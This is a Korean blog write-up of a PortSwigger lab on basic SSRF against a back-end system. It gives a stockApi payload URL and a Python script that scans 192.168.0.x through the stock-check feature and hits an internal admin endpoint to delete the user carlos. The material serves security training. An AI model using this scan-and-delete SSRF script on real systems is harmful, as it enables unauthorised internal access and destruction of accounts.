---
title: "Basic SSRF against another back-end system"
date: 2026-07-17 16:38:00 +0900
categories: ["PortSwigger", "Server-side request forgery (SSRF)"]
tags: []
render_with_liquid: false
notion_id: "3a0eaafe-e12e-8071-8d39-e354cbd6bfc3"
notion_url: "https://app.notion.com/p/Basic-SSRF-against-another-back-end-system-3a0eaafee12e80718d39e354cbd6bfc3"
notion_last_edited: "2026-12-30T13:13:00.000Z"
---

<div class="notion-page" markdown="1">

출처: <a href="https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system">https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system</a>

### 문제 설명
{: id="문제-설명"}

이 실습에는 내부 시스템에서 데이터를 가져오는 재고 확인 기능이 있다.

실습을 해결하려면 재고 확인 기능을 사용하여 내부 <code>192.168.0.X</code> 범위를 스캔해 포트 <code>8080</code>의 관리 인터페이스를 찾은 다음, 이를 사용하여 사용자 <code>carlos</code>를 삭제해야 한다.

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### 문제 풀이
{: id="문제-풀이"}

재고 확인 요청의 stockApi 값을 조작하면 서버가 지정한 내부 주소로 요청을 보낸다. 이번에는 관리 인터페이스가 있는 IP를 모르므로 IP 주소의 마지막 옥텟을 바꾸며 응답을 비교했다.

```plaintext
http://192.168.0.{}:8080/admin/delete?username=carlos
```

```sql
import os
import requests

url = "https://0a8e008a032311868075991900af0038.web-security-academy.net/product/stock"

for i in range(2, 255):
    post_data = {
        "stockApi": f"http://192.168.0.{i}:8080/admin/delete?username=carlos"
    }

    res = requests.post(url, data=post_data)

    if "Internal Server Error" not in res.text:
        print(f"Found the internal server at 192.168.0.{i}")
        break
    else:
        print(f"192.168.0.{i} is not the internal server.")

```

이번 실습 인스턴스에서는 대상 IP가 192.168.0.87이었다.

<div class="notion-blank"></div>

</div>
